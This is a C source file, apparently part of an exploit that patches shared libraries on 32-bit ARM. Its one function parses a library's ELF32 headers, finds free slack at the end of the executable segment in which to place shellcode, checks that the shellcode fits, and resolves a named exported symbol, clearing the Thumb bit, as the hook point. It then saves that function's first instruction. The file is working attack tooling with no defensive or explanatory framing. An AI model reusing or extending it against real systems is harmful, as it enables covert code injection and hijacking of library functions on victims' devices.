#include <string.h>
#include <errno.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <linux/elf.h>
#include <stdio.h>

/* ELF32 parser for the 32-bit userspace variant. */

int find_hook_target(const char *lib, const char *symname,
    uint64_t *hook_target, uint64_t *payload_target,
    uint32_t *first_insn, size_t sc_size)
{
    uint32_t hook_off = 0, shell_off = 0;
    int fd = open(lib, O_RDONLY);
    if (fd < 0) { printf("open %s: %s\n", lib, strerror(errno)); return 1; }

    Elf32_Ehdr hdr;
    read(fd, &hdr, sizeof(hdr));

    uint32_t exec_off = 0, exec_vaddr = 0;
    for (int i = 0; i < hdr.e_phnum; i++) {
        Elf32_Phdr ph;
        lseek(fd, hdr.e_phoff + i * sizeof(ph), SEEK_SET);
        read(fd, &ph, sizeof(ph));
        if (ph.p_type == PT_LOAD && (ph.p_flags & PF_X)) {
            exec_off = ph.p_offset;
            exec_vaddr = ph.p_vaddr;
            shell_off = ph.p_offset + ph.p_filesz; /* tail of exec segment */
            break;
        }
    }
    if (!exec_off && !exec_vaddr) { close(fd); return 1; }

    /* tail-page slack check */
    uint32_t page_rem = shell_off & 0xFFF;
    uint32_t slack = page_rem ? 4096 - page_rem : 0;
    if (sc_size > slack) {
        printf("shellcode %zu > tail slack %u\n", sc_size, slack);
        close(fd); return 1;
    }

    /* find .dynsym + .dynstr */
    Elf32_Shdr str_shdr;
    lseek(fd, hdr.e_shoff + hdr.e_shstrndx * sizeof(Elf32_Shdr), SEEK_SET);
    read(fd, &str_shdr, sizeof(str_shdr));

    uint32_t dynstr = 0, dynsym_off = 0, dynsym_sz = 0;
    for (int i = 0; i < hdr.e_shnum; i++) {
        Elf32_Shdr sh;
        lseek(fd, hdr.e_shoff + i * sizeof(sh), SEEK_SET);
        read(fd, &sh, sizeof(sh));
        char name[32];
        lseek(fd, str_shdr.sh_offset + sh.sh_name, SEEK_SET);
        read(fd, name, sizeof(name)-1); name[31]=0;
        if (!strcmp(name, ".dynstr")) dynstr = sh.sh_offset;
        if (!strcmp(name, ".dynsym")) { dynsym_off = sh.sh_offset; dynsym_sz = sh.sh_size; }
    }

    /* find symbol */
    hook_off = 0;
    for (uint32_t i = 0; i < dynsym_sz / sizeof(Elf32_Sym); i++) {
        Elf32_Sym sym;
        lseek(fd, dynsym_off + i * sizeof(sym), SEEK_SET);
        read(fd, &sym, sizeof(sym));
        char name[200];
        lseek(fd, dynstr + sym.st_name, SEEK_SET);
        read(fd, name, sizeof(name)-1); name[199]=0;
        if (!strcmp(name, symname)) {
            /* ARM32: Thumb bit (bit 0) is set in st_value for Thumb functions */
            uint32_t addr = sym.st_value & ~1u;
            hook_off = addr - exec_vaddr + exec_off;
            break;
        }
    }
    if (!hook_off) { printf("symbol %s not found\n", symname); close(fd); return 1; }

    lseek(fd, hook_off, SEEK_SET);
    read(fd, first_insn, 4);

    *hook_target = hook_off;
    *payload_target = shell_off;
    close(fd);
    return 0;
}

